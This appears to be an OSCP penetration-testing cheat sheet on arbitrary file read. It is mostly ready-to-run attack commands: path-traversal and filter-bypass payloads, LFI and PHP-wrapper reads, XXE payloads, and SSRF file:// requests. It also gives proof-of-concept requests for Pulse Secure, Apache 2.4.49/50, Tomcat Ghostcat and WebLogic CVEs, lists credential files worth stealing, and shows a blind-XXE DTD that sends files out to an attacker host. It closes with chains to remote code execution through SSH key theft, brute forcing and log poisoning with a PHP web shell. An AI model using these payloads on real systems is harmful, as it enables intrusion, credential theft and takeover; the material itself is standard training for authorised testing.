# Arbitrary File Read — Complete OSCP Guide

> `<ATTACKER_IP>` = your machine | `<TARGET_IP>` = target | Every path, every technique, every file worth reading.

---

## Table of Contents

1. [What is Arbitrary File Read](#1-what-is-arbitrary-file-read)
2. [Where It Appears](#2-where-it-appears)
3. [Detection Payloads](#3-detection-payloads)
4. [Path Traversal — Every Variant](#4-path-traversal--every-variant)
5. [LFI — Local File Inclusion](#5-lfi--local-file-inclusion)
6. [PHP Wrappers for File Read](#6-php-wrappers-for-file-read)
7. [XXE — XML External Entity File Read](#7-xxe--xml-external-entity-file-read)
8. [SSRF → File Read](#8-ssrf--file-read)
9. [CVE-Based Arbitrary File Read (With PoC)](#9-cve-based-arbitrary-file-read-with-poc)
10. [High-Value Files to Read](#10-high-value-files-to-read)
11. [Chaining File Read to RCE](#11-chaining-file-read-to-rce)
12. [Filter Bypasses](#12-filter-bypasses)
13. [Quick Reference Card](#13-quick-reference-card)

---

## 1. What is Arbitrary File Read

An attacker controls a filename/path parameter that the server uses to open and return a file — without proper validation/restriction on WHICH file can be requested.

```
Normal: /download.php?file=report.pdf       -> serves report.pdf
Attack: /download.php?file=../../../../etc/passwd -> serves /etc/passwd
```

**Root causes:**
- Path traversal (`../`) not filtered in file parameters
- LFI — `include()` / `require()` using user input
- XXE — XML parser resolving external entity references
- SSRF using `file://` protocol
- Vulnerable software (CVE) that exposes a read endpoint

---

## 2. Where It Appears

```
GET parameters:
  ?file=        ?path=        ?page=        ?template=
  ?doc=         ?read=        ?load=        ?view=
  ?include=     ?dir=         ?folder=      ?lang=
  ?download=    ?filename=    ?report=      ?log=

POST body:
  filename=     path=         file=

Headers:
  X-File:       X-Path:

API endpoints:
  /api/read?path=
  /api/download?file=
  /api/export?template=

Features to test:
  File download buttons
  PDF/report export
  Log viewer pages
  Language/template selection
  Profile picture/avatar display
  Import/upload preview
  Backup download
```

---

## 3. Detection Payloads

```bash
# Simplest confirmation -- try to read /etc/passwd
curl "http://<TARGET_IP>/download.php?file=/etc/passwd"
curl "http://<TARGET_IP>/page.php?page=../../../../etc/passwd"
curl "http://<TARGET_IP>/view.php?path=../../../etc/passwd"

# Windows equivalent
curl "http://<TARGET_IP>/download.php?file=C:\Windows\win.ini"
curl "http://<TARGET_IP>/download.php?file=C:/Windows/win.ini"
curl "http://<TARGET_IP>/download.php?file=../../Windows/win.ini"

# Confirmation you got it -- look for these strings in response
curl -s "http://<TARGET_IP>/file.php?path=../../../../etc/passwd" | grep "root:"
curl -s "http://<TARGET_IP>/file.php?path=../../../Windows/win.ini" | grep "extensions"
```

---

## 4. Path Traversal — Every Variant

```bash
# Standard traversal -- try increasing depth until it works
../../../../etc/passwd
../../../../../etc/passwd
../../../../../../etc/passwd
../../../../../../../etc/passwd
../../../../../../../../etc/passwd

# Absolute path (when traversal is filtered but absolute paths work)
/etc/passwd
/etc/shadow
C:/Windows/win.ini
C:\Windows\win.ini

# URL encoded
..%2F..%2F..%2Fetc%2Fpasswd
..%2f..%2f..%2fetc%2fpasswd

# Double URL encoded (WAF decodes once, app decodes twice)
..%252F..%252F..%252Fetc%252Fpasswd

# Mixed encoding
..%2F..%2F..\/etc/passwd

# Unicode / UTF-8 encoded slash
..%c0%af..%c0%af..%c0%afetc%c0%afpasswd
..%c1%9c..%c1%9c..%c1%9cetc%c1%9cpasswd

# Null byte (PHP < 5.3.4 -- truncates after null, bypasses extension append)
../../../../etc/passwd%00
../../../../etc/passwd%00.php

# Dot encoding (some filters strip .. but not encoded dots)
%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd
%2e%2e/%2e%2e/%2e%2e/etc/passwd

# Path normalization bypass (filter strips ../ but not ..../)
....//....//....//etc/passwd
....//...//.../etc/passwd

# Windows UNC path
\\<ATTACKER_IP>\share\file.txt

# Windows path with forward slashes
C:/Windows/System32/drivers/etc/hosts
C:/Users/Administrator/Desktop/root.txt

# Bypass when only ../ at start is filtered (app prepends a directory)
# App does: /var/www/files/ + user_input
# Filter removes leading ../
# Bypass: use absolute path
/etc/passwd
```

---

## 5. LFI — Local File Inclusion

```bash
# PHP include() with user input -- full LFI section
# See also the Apache Log Poisoning guide for LFI -> RCE chain

# Basic LFI detection
curl "http://<TARGET_IP>/index.php?page=../../../../etc/passwd"
curl "http://<TARGET_IP>/index.php?lang=../../../../etc/passwd"

# App appends .php extension? Use null byte (PHP < 5.3.4) or PHP wrappers
curl "http://<TARGET_IP>/index.php?page=../../../../etc/passwd%00"

# Automated LFI fuzzing
ffuf -u "http://<TARGET_IP>/index.php?page=FUZZ" \
  -w /usr/share/seclists/Fuzzing/LFI/LFI-Jhaddix.txt -mc 200

# Interesting Linux files to read via LFI
/etc/passwd
/etc/shadow
/etc/hosts
/etc/hostname
/proc/self/environ       <- may contain env vars with secrets
/proc/self/cmdline       <- command line of current process
/proc/self/status
/proc/version
/proc/net/tcp            <- listening ports and connections
/var/log/apache2/access.log   <- poison this for RCE (see log poisoning guide)
/var/log/auth.log
/home/<user>/.ssh/id_rsa
/root/.ssh/id_rsa
/var/www/html/config.php
/var/www/html/.env
```

---

## 6. PHP Wrappers for File Read

```bash
# php://filter -- read ANY file as base64 (bypasses include restrictions)
# Best for reading PHP source code that would otherwise just EXECUTE
curl "http://<TARGET_IP>/index.php?page=php://filter/convert.base64-encode/resource=/etc/passwd"
curl "http://<TARGET_IP>/index.php?page=php://filter/read=convert.base64-encode/resource=../../../../etc/passwd"
curl "http://<TARGET_IP>/index.php?page=php://filter/read=convert.base64-encode/resource=config.php"

# Decode the base64 output
curl -s "http://<TARGET_IP>/index.php?page=php://filter/convert.base64-encode/resource=/etc/passwd" | base64 -d

# Read application source files (important for finding SQLi/RCE in source)
curl -s "http://<TARGET_IP>/index.php?page=php://filter/convert.base64-encode/resource=index.php" | base64 -d
curl -s "http://<TARGET_IP>/index.php?page=php://filter/convert.base64-encode/resource=config.php" | base64 -d
curl -s "http://<TARGET_IP>/index.php?page=php://filter/convert.base64-encode/resource=login.php" | base64 -d
curl -s "http://<TARGET_IP>/index.php?page=php://filter/convert.base64-encode/resource=db.php" | base64 -d

# Other PHP wrappers for file read
curl "http://<TARGET_IP>/index.php?page=file:///etc/passwd"

# php://input -- (for RCE, see Log Poisoning guide)
curl -X POST "http://<TARGET_IP>/index.php?page=php://input" -d "<?php system('id'); ?>"

# data:// wrapper (another RCE path)
curl "http://<TARGET_IP>/index.php?page=data://text/plain;base64,PD9waHAgc3lzdGVtKCdpZCcpOyA/Pg=="
# PD9waHAgc3lzdGVtKCdpZCcpOyA/Pg== = <?php system('id'); ?>
```

---

## 7. XXE — XML External Entity File Read

```bash
# When app accepts XML input -- inject an entity that reads a local file
# Classic XXE payload
curl -X POST http://<TARGET_IP>/api/parse \
  -H "Content-Type: application/xml" \
  -d '<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<root><data>&xxe;</data></root>'

# Read /etc/shadow
curl -X POST http://<TARGET_IP>/api/parse \
  -H "Content-Type: application/xml" \
  -d '<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/shadow">
]>
<root><data>&xxe;</data></root>'

# Windows file read via XXE
curl -X POST http://<TARGET_IP>/api/parse \
  -H "Content-Type: application/xml" \
  -d '<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///C:/Windows/win.ini">
]>
<root><data>&xxe;</data></root>'

# Read SSH private key
curl -X POST http://<TARGET_IP>/api/parse \
  -H "Content-Type: application/xml" \
  -d '<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///root/.ssh/id_rsa">
]>
<root><data>&xxe;</data></root>'

# Blind XXE -- when output isn't reflected directly, use OOB to exfiltrate
# Step 1: host this XML on your server as evil.dtd
cat > evil.dtd << 'EOF'
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://<ATTACKER_IP>/?data=%file;'>">
%eval;
%exfil;
EOF
python3 -m http.server 80

# Step 2: send this payload to the target
curl -X POST http://<TARGET_IP>/api/parse \
  -H "Content-Type: application/xml" \
  -d '<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY % xxe SYSTEM "http://<ATTACKER_IP>/evil.dtd">
  %xxe;
]>
<root><data>test</data></root>'
# Watch your listener for the /etc/passwd content in the query string
```

---

## 8. SSRF → File Read

```bash
# If app makes server-side HTTP/URL requests -- use file:// protocol
curl "http://<TARGET_IP>/fetch?url=file:///etc/passwd"
curl "http://<TARGET_IP>/proxy?url=file:///etc/shadow"
curl "http://<TARGET_IP>/preview?src=file:///etc/hosts"

# dict:// gopher:// ftp:// sometimes work too
curl "http://<TARGET_IP>/fetch?url=dict://127.0.0.1:22/"
```

---

## 9. CVE-Based Arbitrary File Read (With PoC)

### CVE-2019-11510 — Pulse Secure VPN Pre-Auth File Read

```bash
# Affects Pulse Secure VPN < 8.1R15.1, 8.2, 8.3R7.1, 9.0R3.4
# Read /etc/passwd without authentication
curl -H "User-Agent: Mozilla/5.0" \
  "https://<TARGET_IP>/dana-na/../dana/html5acc/guacamole/../../../../../../../etc/passwd?/dana/html5acc/guacamole/"

# Read session files (contains active session tokens -> hijack admin sessions)
curl "https://<TARGET_IP>/dana-na/../dana/html5acc/guacamole/../../../../../../../data/runtime/mtmp/system" \
  --path-as-is -k

# Check if vulnerable
curl -sk "https://<TARGET_IP>/dana-na/auth/url_default/welcome.cgi" | grep -i "pulse\|juniper"

# searchsploit
searchsploit pulse secure
# 47287 -- original PoC
```

### CVE-2021-21972 — VMware vCenter SSRF/File Read

```bash
# Unauthenticated file read via upload endpoint
curl -X POST "https://<TARGET_IP>/ui/vropspluginui/rest/services/uploadova" \
  -H "Content-Type: multipart/form-data" \
  -F "uploadFile=@/etc/passwd;type=application/octet-stream"

searchsploit vcenter 2021
```

### CVE-2020-14882 / 14883 — Oracle WebLogic File Read

```bash
# Path traversal on WebLogic console
curl "http://<TARGET_IP>:7001/console/images/%252E%252E%252Fconsole.portal" \
  --path-as-is

searchsploit weblogic
```

### CVE-2019-0230 — Apache Struts File Read

```bash
searchsploit struts 2019
```

### CVE-2021-41773 / CVE-2021-42013 — Apache 2.4.49/2.4.50 Path Traversal + RCE

```bash
# File read (2.4.49)
curl "http://<TARGET_IP>/cgi-bin/.%2e/.%2e/.%2e/.%2e/etc/passwd"
curl "http://<TARGET_IP>/cgi-bin/.%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd"

# 2.4.50 bypass
curl "http://<TARGET_IP>/cgi-bin/%%32%65%%32%65/%%32%65%%32%65/%%32%65%%32%65/%%32%65%%32%65/etc/passwd"

# Check version
curl -I http://<TARGET_IP>/
searchsploit apache 2.4.49
```

### CVE-2020-1938 — Apache Tomcat Ghostcat (AJP File Read)

```bash
# Reads any file from the web application via the AJP connector (port 8009)
pip3 install ajpy
# or use the public ghostcat PoC:
git clone https://github.com/YDHCUI/CNVD-2020-10487-Tomcat-Ajp-lfi.git
python3 CNVD-2020-10487-Tomcat-Ajp-lfi.py <TARGET_IP> -p 8009 -f WEB-INF/web.xml
python3 CNVD-2020-10487-Tomcat-Ajp-lfi.py <TARGET_IP> -p 8009 -f /etc/passwd

searchsploit ghostcat
searchsploit tomcat ajp
```

### CVE-2018-7600 — Drupalgeddon2 (includes file read component)

```bash
searchsploit drupal 2018
# 44449 -- Drupalgeddon2 RCE (also allows file read)
```

### Generic CVE Research Workflow

```bash
# After identifying software + version from enumeration:
searchsploit <software_name>
searchsploit <software_name> <version>
searchsploit file read
searchsploit path traversal

# Then verify the version is in vulnerable range and run the PoC
```

---

## 10. High-Value Files to Read

### Linux

```bash
# Credentials & users
/etc/passwd                          # user accounts
/etc/shadow                          # password hashes (needs root-level read)
/etc/group                           # group memberships
/etc/sudoers                         # sudo configuration

# SSH keys (try for every user in /etc/passwd)
/root/.ssh/id_rsa
/root/.ssh/authorized_keys
/home/<user>/.ssh/id_rsa
/home/<user>/.ssh/authorized_keys

# System info
/etc/hostname
/etc/hosts
/etc/resolv.conf                     # DNS servers
/proc/version                        # kernel version
/proc/self/environ                   # environment variables of web process
/proc/self/cmdline                   # exact command that started the process
/proc/net/tcp                        # open TCP connections
/proc/net/fds                        # file descriptors

# Web app configs (adjust paths for your target)
/var/www/html/config.php
/var/www/html/wp-config.php
/var/www/html/.env
/var/www/html/configuration.php      # Joomla
/var/www/html/app/etc/local.xml      # Magento
/var/www/html/config/database.php    # CodeIgniter
/etc/apache2/apache2.conf
/etc/apache2/sites-enabled/000-default.conf
/etc/nginx/nginx.conf
/etc/nginx/sites-enabled/default

# Log files (for log poisoning -> RCE chain)
/var/log/apache2/access.log
/var/log/apache2/error.log
/var/log/nginx/access.log
/var/log/auth.log
/var/log/syslog

# Bash history
/root/.bash_history
/home/<user>/.bash_history

# Cron jobs
/etc/crontab
/var/spool/cron/crontabs/root

# VPN / Network configs
/etc/openvpn/*.conf
/etc/ipsec.conf
```

### Windows

```bash
C:/Windows/win.ini                   # classic confirmation target
C:/Windows/System32/drivers/etc/hosts
C:/Windows/System32/drivers/etc/networks
C:/Windows/repair/SAM               # SAM database (offline hash dump)
C:/Windows/System32/config/SAM
C:/Windows/System32/config/SYSTEM
C:/Windows/System32/config/SECURITY
C:/Users/Administrator/Desktop/root.txt    # OSCP flag location
C:/Users/<user>/Desktop/user.txt
C:/inetpub/wwwroot/web.config             # IIS credentials
C:/Windows/System32/inetsrv/config/applicationHost.config
C:/Users/<user>/AppData/Roaming/Microsoft/Windows/PowerShell/PSReadline/ConsoleHost_history.txt
C:/ProgramData/Paessler/PRTG Network Monitor/PRTG Configuration.dat
```

---

## 11. Chaining File Read to RCE

```bash
# Chain 1: Read /etc/passwd -> identify users -> brute force SSH
curl -s "http://<TARGET_IP>/download.php?file=../../../../etc/passwd" | grep "bash"
# -> found user "charix" -> hydra -l charix -P rockyou.txt ssh://<TARGET_IP>

# Chain 2: Read SSH private key -> SSH in directly
curl -s "http://<TARGET_IP>/download.php?file=../../../../root/.ssh/id_rsa" > id_rsa
chmod 600 id_rsa
ssh -i id_rsa root@<TARGET_IP>

# Chain 3: Read web app config -> get DB creds -> log into DB -> read more
curl -s "http://<TARGET_IP>/page.php?page=php://filter/convert.base64-encode/resource=config.php" | base64 -d
# -> found: DB_PASS=Sup3rS3cr3t -> mysql -h <TARGET_IP> -u root -p'Sup3rS3cr3t'

# Chain 4: LFI + Log Poisoning -> RCE
# Step 1: Confirm LFI reads log file
curl "http://<TARGET_IP>/page.php?page=../../../../var/log/apache2/access.log"
# Step 2: Inject PHP into User-Agent (see Apache Log Poisoning guide)
curl -s http://<TARGET_IP>/ -A "<?php system(\$_GET['c']); ?>"
# Step 3: Trigger via LFI
curl "http://<TARGET_IP>/page.php?page=../../../../var/log/apache2/access.log&c=id"

# Chain 5: Read /proc/self/environ -> if HTTP_USER_AGENT is reflected -> RCE
curl "http://<TARGET_IP>/page.php?page=../../../../proc/self/environ"
# If User-Agent appears in output:
curl -s -A "<?php system('id'); ?>" "http://<TARGET_IP>/page.php?page=../../../../proc/self/environ"
```

---

## 12. Filter Bypasses

```bash
# "../" stripped -- use encoding
%2e%2e%2f
%2e%2e/
..%2f
%2e%2e%5c                             # Windows backslash encoded

# "../" stripped recursively -- use nested version
....//....//....//etc/passwd          # strips inner ../ leaving ../

# Extension forced (.php appended) -- PHP null byte (PHP < 5.3.4)
../../../../etc/passwd%00

# Extension forced -- use php://filter wrapper instead
php://filter/convert.base64-encode/resource=../../../../etc/passwd

# Path validation checks absolute path -- use traversal sequences
# App checks: if path starts with /var/www/html -> allow
# Bypass: /var/www/html/../../../../etc/passwd

# Keyword "etc" or "passwd" blocked -- use encoding
/etc%2fpasswd
/%65%74%63/%70%61%73%73%77%64          # full encoding of /etc/passwd
```

---

## 13. Quick Reference Card

```
====================================================================
 ARBITRARY FILE READ — OSCP QUICK REFERENCE
====================================================================
 <ATTACKER_IP> = your machine     <TARGET_IP> = target
====================================================================

[PARAMETERS TO TEST]
  ?file=  ?path=  ?page=  ?template=  ?doc=  ?load=  ?view=  ?lang=

[BASIC TRAVERSAL]
  ../../../../etc/passwd
  ../../../../etc/shadow
  ../../../../../../../etc/passwd   (increase depth until hit)

[CONFIRM ON WINDOWS]
  ../../../../Windows/win.ini
  C:/Windows/win.ini

[PHP WRAPPERS -- read source code without executing]
  php://filter/convert.base64-encode/resource=config.php
  php://filter/convert.base64-encode/resource=../../../../etc/passwd
  (pipe output through base64 -d to decode)

[XXE FILE READ]
  <?xml version="1.0"?>
  <!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
  <root><data>&xxe;</data></root>

[ENCODING BYPASSES]
  ..%2F..%2F..%2Fetc%2Fpasswd       (URL encoded /)
  ..%252F..%252F (double encoded)
  ....//....//etc/passwd             (nested filter bypass)
  ../../../../etc/passwd%00          (null byte, PHP < 5.3.4)

[CVE SHORTCUTS]
  Pulse VPN:    /dana-na/../../../../../etc/passwd
  Apache 2.4.49: /cgi-bin/.%2e/.%2e/.%2e/.%2e/etc/passwd
  Tomcat AJP:   python3 ghostcat.py <TARGET_IP> -f /etc/passwd

[TOP FILES TO READ]
  Linux:   /etc/passwd  /etc/shadow  /root/.ssh/id_rsa
           /proc/self/environ  /var/log/apache2/access.log
           /var/www/html/config.php  /root/.bash_history
  Windows: C:/Windows/win.ini  C:/inetpub/wwwroot/web.config
           C:/Windows/repair/SAM  C:/Users/Admin/Desktop/root.txt

[CHAIN TO RCE]
  File read -> /root/.ssh/id_rsa -> ssh -i id_rsa root@<TARGET_IP>
  File read -> config.php -> DB creds -> more access
  LFI + /var/log/apache2/access.log -> log poisoning -> RCE

[TOOLS]
  ffuf -u "http://<TARGET_IP>/page.php?page=FUZZ" \
       -w /usr/share/seclists/Fuzzing/LFI/LFI-Jhaddix.txt
  searchsploit file read
  searchsploit path traversal
====================================================================
```

---

*Authorized pentesting / OSCP lab use only.*
